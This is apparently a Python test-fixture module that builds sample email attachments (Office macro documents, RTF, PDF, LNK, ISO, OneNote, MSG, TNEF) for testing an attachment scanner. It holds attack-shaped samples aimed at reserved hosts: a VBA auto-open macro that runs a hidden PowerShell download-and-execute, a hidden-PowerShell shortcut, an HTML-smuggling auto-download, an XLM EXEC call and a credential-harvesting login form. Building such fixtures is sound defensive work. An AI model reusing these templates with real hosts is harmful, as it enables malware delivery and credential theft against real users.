"""Échantillons INOFFENSIFS pour les essais des pièces jointes : construits par ce module, aucun ne contient de code nuisible.

Les macros, raccourcis et scripts ne font que mentionner les fonctions surveillées, vers des adresses réservées (.invalid,
.test). Sert aux tests unitaires (tests/test_files*.py) et à la vérification sur le banc (verif_pj.py).
"""
from __future__ import annotations

import base64
import io
import struct
import tarfile
import uuid
import zipfile
import zlib
from email.message import EmailMessage

# L'écriture en deux morceaux évite que ce fichier soit lui-même signalé par un antivirus.
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}" + b"$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
BENCH_VIRUS = b"SPAMBUNTU-VIRUS-" + b"DE-TEST"
FREE, END, FATSECT = 0xFFFFFFFF, 0xFFFFFFFE, 0xFFFFFFFD


# --------------------------------------------------------------------------- fichier composé (OLE2)

def cfb(streams: dict, clsids: dict | None = None) -> bytes:
    """Fichier composé version 3. `streams` : {"Dossier/Flux": contenu} ; `clsids` : {"" ou "Dossier": identifiant}."""
    clsids = clsids or {}
    entries = [{"name": "Root Entry", "type": 5, "path": "", "children": []}]
    index = {"": 0}
    for path in streams:
        parts = path.split("/")
        for depth in range(1, len(parts) + 1):
            sub = "/".join(parts[:depth])
            if sub in index:
                continue
            index[sub] = len(entries)
            entries.append({"name": parts[depth - 1], "type": 2 if depth == len(parts) else 1, "path": sub, "children": []})
            entries[index["/".join(parts[:depth - 1])]]["children"].append(index[sub])
    sectors, fat, mini, minifat = [], [], bytearray(), []

    def store(data):
        if not data:
            return END
        first = len(sectors)
        blocks = [data[i:i + 512].ljust(512, b"\0") for i in range(0, len(data), 512)]
        for n, block in enumerate(blocks):
            sectors.append(block)
            fat.append(first + n + 1 if n + 1 < len(blocks) else END)
        return first
    for entry in entries[1:]:
        entry["start"], entry["size"] = END, 0
        if entry["type"] == 2:
            data = streams[entry["path"]]
            entry["size"] = len(data)
            if len(data) >= 4096:
                entry["start"] = store(data)
            elif data:
                entry["start"] = len(mini) // 64
                count = (len(data) + 63) // 64
                minifat += [entry["start"] + n + 1 if n + 1 < count else END for n in range(count)]
                mini += data.ljust(count * 64, b"\0")
    entries[0]["start"], entries[0]["size"] = store(bytes(mini)), len(mini)
    minifat_start = store(struct.pack(f"<{len(minifat)}I", *minifat).ljust((len(minifat) * 4 + 511) // 512 * 512, b"\xff")) if minifat else END
    directory = bytearray()
    links = {}
    for entry in entries:                                    # arbre dégénéré en liste (triée comme l'exige le format) : valide pour les lecteurs
        order = sorted(entry["children"], key=lambda i: (len(entries[i]["name"]), entries[i]["name"].upper()))
        entry["child"] = order[0] if order else FREE
        for a, b in zip(order, [*order[1:], FREE]):
            links[a] = b
    for n, entry in enumerate(entries):
        name = entry["name"].encode("utf-16-le") + b"\0\0"
        clsid = uuid.UUID(clsids[entry["path"]]).bytes_le if entry["path"] in clsids else bytes(16)
        directory += name.ljust(64, b"\0") + struct.pack("<HBB", len(name), entry["type"], 1) + struct.pack("<III", FREE, links.get(n, FREE), entry["child"])
        directory += clsid + bytes(20) + struct.pack("<IQ", entry["start"], entry["size"])
    while len(directory) % 512:
        directory += bytes(64) + struct.pack("<HBB", 0, 0, 0) + struct.pack("<III", FREE, FREE, FREE) + bytes(48)
    dir_start = store(bytes(directory))
    count = 1
    while (len(fat) + count + 127) // 128 > count:
        count += 1
    fat_start = len(sectors)
    fat += [FATSECT] * count
    raw = struct.pack(f"<{len(fat)}I", *fat).ljust(count * 512, b"\xff")
    sectors += [raw[i:i + 512] for i in range(0, count * 512, 512)]
    header = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(16) + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + bytes(6)
    header += struct.pack("<IIIIIIIII", 0, count, dir_start, 0, 4096, minifat_start, (len(minifat) * 4 + 511) // 512, END, 0)
    header += struct.pack("<109I", *[fat_start + i for i in range(count)], *[FREE] * (109 - count))
    return header + b"".join(sectors)


# --------------------------------------------------------------------------- VBA

def vba_compress(data: bytes) -> bytes:
    """[MS-OVBA] 2.4.1.3 : compression, avec de vraies références arrière."""
    out = bytearray(b"\x01")
    for start in range(0, len(data), 4096):
        chunk, pos, body = data[start:start + 4096], 0, bytearray()
        while pos < len(chunk):
            flags, tokens = 0, bytearray()
            for bit in range(8):
                if pos >= len(chunk):
                    break
                bits = max((pos - 1).bit_length() if pos else 0, 4)
                longest, distance = 0, 0
                limit = min((0xFFFF >> bits) + 3, len(chunk) - pos)
                for back in range(1, min(pos, 1 << bits) + 1):
                    size = 0
                    while size < limit and chunk[pos - back + size] == chunk[pos + size]:
                        size += 1
                    if size > longest:
                        longest, distance = size, back
                    if longest == limit:
                        break
                if longest >= 3:
                    flags |= 1 << bit
                    tokens += struct.pack("<H", (distance - 1) << (16 - bits) | (longest - 3))
                    pos += longest
                else:
                    tokens.append(chunk[pos])
                    pos += 1
            body.append(flags)
            body += tokens
        out += struct.pack("<H", 0x8000 | 0x3000 | (len(body) - 1)) + body
    return bytes(out)


def vba_streams(modules: dict, prefix: str = "", stomped: bool = False) -> dict:
    """Flux d'un projet VBA : {nom de module: code}."""
    def record(ident, value):
        return struct.pack("<HI", ident, len(value)) + value
    raw = record(0x01, struct.pack("<I", 1)) + record(0x02, struct.pack("<I", 0x409)) + record(0x14, struct.pack("<I", 0x409)) + record(0x03, struct.pack("<H", 1252))
    raw += record(0x04, b"VBAProject") + record(0x05, b"") + record(0x40, b"") + record(0x06, b"") + record(0x3D, b"") + record(0x07, struct.pack("<I", 0)) + record(0x08, struct.pack("<I", 0))
    raw += struct.pack("<HIIH", 0x09, 4, 1, 1) + record(0x0C, b"") + record(0x3C, b"") + record(0x0F, struct.pack("<H", len(modules))) + record(0x13, b"\xff\xff")
    out = {}
    for name, code in modules.items():
        cache = b"\x01\x16\x03\x00" + bytes(60)
        raw += record(0x19, name.encode()) + record(0x47, name.encode("utf-16-le")) + record(0x1A, name.encode()) + record(0x32, name.encode("utf-16-le"))
        raw += record(0x1C, b"") + record(0x48, b"") + record(0x31, struct.pack("<I", len(cache))) + record(0x1E, struct.pack("<I", 0)) + record(0x2C, struct.pack("<H", 0xFFFF))
        raw += record(0x21, b"") + record(0x2B, b"")
        source = f'Attribute VB_Name = "{name}"\r\n{code}'.replace("\r\n", "\n").replace("\n", "\r\n").encode("cp1252")
        out[f"{prefix}VBA/{name}"] = cache + (b"" if stomped else vba_compress(source))
    out[f"{prefix}VBA/dir"] = vba_compress(raw + record(0x10, b""))
    out[f"{prefix}VBA/_VBA_PROJECT"] = b"\xcc\x61\xff\xff\x00\x00\x00"
    out[f"{prefix}PROJECT"] = b'ID="{00000000-0000-0000-0000-000000000000}"\r\n' + b"".join(f"Module={n}\r\n".encode() for n in modules)
    return out


DROPPER = '''Sub Auto_Open()
    AutoOpen
End Sub
Sub AutoOpen()
    Dim objet As Object, commande As String
    commande = "power" & "shell -w hidden -nop -c " & Chr(34) & "IEX (New-Object Net.WebClient).Down" & "loadString('http://exemple.invalid/essai')" & Chr(34)
    Set objet = CreateObject("WScript.Shell")
    objet.Run commande, 0, False
End Sub
'''
HARMLESS_MACRO = '''Sub MettreEnForme()
    Range("A1").Font.Bold = True
    MsgBox "Tableau mis en forme"
End Sub
'''

_TYPES = ('<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/>'
          '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>')


def zipped(files: dict, method: int = zipfile.ZIP_DEFLATED) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", method) as zf:
        for name, data in files.items():
            zf.writestr(name, data)
    return out.getvalue()


def docx(text: str = "Bonjour, voici le compte rendu.", extra: dict | None = None) -> bytes:
    return zipped({"[Content_Types].xml": _TYPES, "word/document.xml": f"<w:document><w:body><w:p><w:r><w:t>{text}</w:t></w:r></w:p></w:body></w:document>",
                   "word/_rels/document.xml.rels": "<Relationships></Relationships>", **(extra or {})})


def docm(code: str = DROPPER, **kw) -> bytes:
    return docx(extra={"word/vbaProject.bin": cfb(vba_streams({"ThisDocument": "", "Module1": code}, **kw))})


def xlsx(extra: dict | None = None) -> bytes:
    return zipped({"[Content_Types].xml": _TYPES, "xl/workbook.xml": "<workbook><sheets><sheet name='Feuil1'/></sheets></workbook>",
                   "xl/worksheets/sheet1.xml": "<worksheet/>", **(extra or {})})


def xlsx_xlm() -> bytes:
    return xlsx({"xl/macrosheets/sheet1.xml": "<macrosheet><c><f>EXEC(\"calc.exe\")</f></c></macrosheet>",
                 "xl/workbook.xml": "<workbook><definedNames><definedName name='_xlnm.Auto_Open'>Macro1!A1</definedName></definedNames></workbook>"})


def doc97(code: str = DROPPER) -> bytes:
    return cfb({"WordDocument": b"\xec\xa5\xc1\x00" + bytes(1500), "1Table": bytes(600), **vba_streams({"Module1": code}, "Macros/")})


def xls97_xlm() -> bytes:
    """Classeur BIFF8 avec une feuille de macros Excel 4.0 cachée qui appelle EXEC."""
    def record(ident, body):
        return struct.pack("<HH", ident, len(body)) + body
    bof, eof = record(0x0809, struct.pack("<HHHHII", 0x0600, 0x0005, 0, 0, 0, 0)), record(0x000A, b"")
    label = record(0x0018, struct.pack("<HBBHHHBBBB", 0x20, 0, 1, 0, 0, 1, 0, 0, 0, 0) + b"\0\x01")
    size = len(bof) + len(record(0x0085, bytes(9))) + len(label) + len(eof)
    sheet = record(0x0085, struct.pack("<IBB", size, 1, 1) + b"\x01\x00M")
    formula = record(0x0006, bytes(20) + struct.pack("<H", 8) + b"\x17\x01\x00a" + b"\x42\x01" + struct.pack("<H", 0x006E))
    return cfb({"Workbook": bof + sheet + label + eof + record(0x0809, struct.pack("<HHHHII", 0x0600, 0x0040, 0, 0, 0, 0)) + formula + eof})


def ole_package(name: str, data: bytes) -> bytes:
    """Flux \\x01Ole10Native d'un objet « Package »."""
    label = name.encode("cp1252") + b"\0"
    body = b"\x02\0" + label + b"C:\\essai\\" + label + b"\0\0\x03\0" + struct.pack("<I", len(label)) + label + struct.pack("<I", len(data)) + data
    return struct.pack("<I", len(body)) + body


def docx_with_object(name: str, data: bytes) -> bytes:
    return docx(extra={"word/embeddings/oleObject1.bin": cfb({"\x01Ole10Native": ole_package(name, data)}, {"": "0003000c-0000-0000-c000-000000000046"})})


def equation_native(font: bytes) -> bytes:
    return struct.pack("<HIHIIIII", 28, 0x00020000, 0xC2FB, 100, 0, 0, 0, 0)[:28] + b"\x03\x01\x01\x03\x0a" + b"\x0a\x01\x08\x5a\x5a" + font + b"\0"


def rtf(body: str = "") -> bytes:
    return ("{\\rtf1\\ansi Bonjour\\par " + body + "}").encode("latin-1")


def rtf_object(cls: str, data: bytes, scramble: bool = False) -> bytes:
    name = cls.encode() + b"\0"
    raw = struct.pack("<III", 0x0501, 2, len(name)) + name + struct.pack("<III", 0, 0, len(data)) + data
    digits = raw.hex()
    if scramble:
        digits = "{\\*\\bidon}".join(digits[i:i + 31] + " \r\n" for i in range(0, len(digits), 31))
    return rtf("{\\object\\objemb\\objupdate{\\*\\objdata " + digits + "}}")


# --------------------------------------------------------------------------- PDF, raccourcis, pages

def pdf(objects: list | None = None, catalog: str = "") -> bytes:
    """`objects` : [(dictionnaire, contenu ou None)] ajoutés aux objets de base."""
    out = bytearray(b"%PDF-1.7\n")
    for n, (head, content) in enumerate([(f"/Type /Catalog /Pages 2 0 R {catalog}", None), ("/Type /Pages /Kids [3 0 R] /Count 1", None),
                                         ("/Type /Page /Parent 2 0 R /MediaBox [0 0 200 200]", None), *(objects or [])], 1):
        if content is None:
            out += f"{n} 0 obj\n<< {head} >>\nendobj\n".encode("latin-1")
        else:
            packed = zlib.compress(content)
            out += f"{n} 0 obj\n<< {head} /Filter /FlateDecode /Length {len(packed)} >>\nstream\n".encode("latin-1") + packed + b"\nendstream\nendobj\n"
    return bytes(out + b"trailer << /Root 1 0 R >>\n%%EOF\n")


def pdf_javascript(hidden: bool = False) -> bytes:
    action = b"<< /S /JavaScript /JS (var u = unescape\\('%u4141'\\); app.launchURL\\('http://exemple.invalid/', true\\);) >>"
    if hidden:                                              # l'action est dans un flux d'objets compressé
        return pdf([("/Type /ObjStm /N 1 /First 5", b"9 0  " + action)], "/OpenAction 9 0 R")
    return pdf([(action.decode("latin-1").strip("<> "), None)], "/OpenAction 4 0 R")


def pdf_embedded(name: str, data: bytes) -> bytes:
    return pdf([(f"/Type /Filespec /F ({name}) /EF << /F 5 0 R >>", None), ("/Type /EmbeddedFile", data)], "/Names << /EmbeddedFiles << /Names [(a) 4 0 R] >> >>")


def lnk(target: str = "C:\\Windows\\System32\\cmd.exe", arguments: str = "/c powershell -w hidden -c calc", padding: int = 0) -> bytes:
    flags = 0x2 | 0x20 | 0x80
    head = struct.pack("<I", 0x4C) + uuid.UUID("00021401-0000-0000-c000-000000000046").bytes_le + struct.pack("<II", flags, 0x20) + bytes(48)
    path = target.encode("cp1252") + b"\0"
    info = struct.pack("<7I", 28 + 17 + len(path) + 1, 28, 1, 28, 45, 0, 45 + len(path)) + struct.pack("<IIII", 17, 3, 0, 16) + b"\0" + path + b"\0"
    text = " " * padding + arguments
    return head.ljust(76, b"\0") + info + struct.pack("<H", len(text)) + text.encode("utf-16-le") + struct.pack("<I", 0)


def fake_exe(text: bytes = b"") -> bytes:
    """En-tête de programme Windows sans aucun code : reconnu comme exécutable, impossible à lancer."""
    return (b"MZ" + bytes(58) + struct.pack("<I", 128) + b"This program cannot be run in DOS mode.\r\n$").ljust(128, b"\0") + b"PE\0\0" + bytes(300) + text


def smuggling(payload: bytes, name: str = "facture.zip") -> bytes:
    return (f"<html><body><script>var d=\"{base64.b64encode(payload).decode()}\";var b=atob(d),t=new Uint8Array(b.length);for(var i=0;i<b.length;i++)t[i]=b.charCodeAt(i);"
            f"var a=document.createElement('a');a.href=URL.createObjectURL(new Blob([t]));a.download='{name}';a.click();</script>Votre document se télécharge…</body></html>").encode()


PHISHING_PAGE = ("<html><head><title>Se connecter</title></head><body><h1>Office 365</h1><form action=\"https://collecte.exemple.invalid/envoi.php\" method=\"post\">"
                 "<input name=\"courriel\"><input type=\"password\" name=\"passe\"><button>Se connecter</button></form></body></html>").encode()
SVG_LOGO = b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10" fill="#1e40af"/></svg>'
SVG_ACTIVE = b'<svg xmlns="http://www.w3.org/2000/svg"><script><![CDATA[window.location.href=atob("aHR0cDovL2V4ZW1wbGUuaW52YWxpZC8=");]]></script></svg>'
PNG = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR\0\0\0\x01\0\0\0\x01\x08\x06\0\0\0\x1f\x15\xc4\x89" + bytes(40)


# --------------------------------------------------------------------------- conteneurs

def tar(files: dict, compression: str = "") -> bytes:
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode=f"w:{compression}" if compression else "w") as archive:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return out.getvalue()


def iso(name: str, data: bytes) -> bytes:
    """Image ISO 9660 d'un seul fichier (nom 8.3)."""
    both = lambda n, size: n.to_bytes(size, "little") + n.to_bytes(size, "big")              # noqa: E731

    def entry(ident, sector, size, flags):
        body = b"\0" + both(sector, 4) + both(size, 4) + bytes(7) + bytes([flags, 0, 0]) + both(1, 2) + bytes([len(ident)]) + ident
        body += b"\0" * (len(ident) % 2 == 0)
        return bytes([len(body) + 1]) + body
    root = entry(b"\0", 18, 2048, 2)
    pvd = b"\x01CD001\x01\0" + b" " * 32 + b"ESSAI".ljust(32) + bytes(8) + both(20 + len(data) // 2048, 4) + bytes(32) + both(1, 2) + both(1, 2) + both(2048, 2) + bytes(24) + root
    pvd = (pvd.ljust(813, b" ") + b"0" * 68 + b"\x01").ljust(2048, b"\0")
    listing = root + entry(b"\x01", 18, 2048, 2) + entry(name.upper().encode() + b";1", 19, len(data), 0)
    return bytes(16 * 2048) + pvd + (b"\xffCD001\x01").ljust(2048, b"\0") + listing.ljust(2048, b"\0") + data.ljust((len(data) + 2047) // 2048 * 2048, b"\0")


def onenote(data: bytes, name: str = "facture.hta") -> bytes:
    guid = uuid.UUID("bde316e7-2665-4511-a4c4-8d4d0b7a9eac").bytes_le
    return uuid.UUID("7b5c52e4-d88c-4da7-aeb1-5378d02996d3").bytes_le + bytes(1000) + b"\0\0" + name.encode("utf-16-le") + bytes(40) + guid + struct.pack("<QIQ", len(data), 0, 0) + data + bytes(64)


def msg(name: str, data: bytes, body: str = "Bonjour") -> bytes:
    folder = "__attach_version1.0_#00000000/"
    return cfb({"__properties_version1.0": bytes(32), "__substg1.0_1000001F": body.encode("utf-16-le"), folder + "__substg1.0_3707001F": name.encode("utf-16-le"),
                folder + "__substg1.0_37010102": data, folder + "__properties_version1.0": bytes(8)})


def tnef(name: str, data: bytes) -> bytes:
    attribute = lambda ident, body: b"\x02" + struct.pack("<II", ident, len(body)) + body + struct.pack("<H", sum(body) & 0xFFFF)      # noqa: E731
    return b"\x78\x9f\x3e\x22\x01\x00" + attribute(0x00069002, bytes(14)) + attribute(0x00018010, name.encode("cp1252") + b"\0") + attribute(0x0006800F, data)


def message(attachments: list | None = None, body: str = "Bonjour,\n\nVoici le document demandé.\n", subject: str = "Document", html: str = "",
            sender: str = "alice@expediteur.test", to: str = "marie@exemple.fr") -> bytes:
    """`attachments` : [(nom, contenu)] ou [(nom, contenu, type MIME)]"""
    mail = EmailMessage()
    mail["From"], mail["To"], mail["Subject"] = f"Alice <{sender}>", to, subject
    mail["Date"], mail["Message-ID"] = "Fri, 25 Dec 2026 10:00:00 +0100", f"<{uuid.uuid4().hex}@expediteur.test>"
    mail.set_content(body)
    if html:
        mail.add_alternative(html, subtype="html")
    for name, data, *kind in attachments or []:
        main, _, sub = (kind[0] if kind else "application/octet-stream").partition("/")
        mail.add_attachment(data, maintype=main, subtype=sub, filename=name)
    return mail.as_bytes()
